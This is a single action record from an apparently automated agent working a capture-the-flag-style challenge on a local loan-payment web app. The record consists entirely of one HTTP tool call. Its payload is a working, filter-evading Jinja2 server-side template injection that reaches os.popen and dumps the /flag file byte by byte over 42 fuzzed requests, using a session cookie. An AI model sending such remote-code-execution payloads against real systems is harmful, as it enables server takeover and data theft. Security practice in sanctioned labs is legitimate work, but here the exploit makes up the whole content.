# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":42,"query":{"payment":"100","principal":"{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%set f=g|attr(a~a~'getit'~'em'~a~a)('os')|attr('popen')('od -An -tu1 /flag|tr -s \" \" \"\\n\"|sed \"/^$/d\"|head -{{params(n)}}|tail -1|tr -d \" \"')|attr('read')()%}{%print(f|int)%}","term":"60","u":"_"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"n":[1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42]}},"identifier":"ssti_flag_bytes_dump"}
```

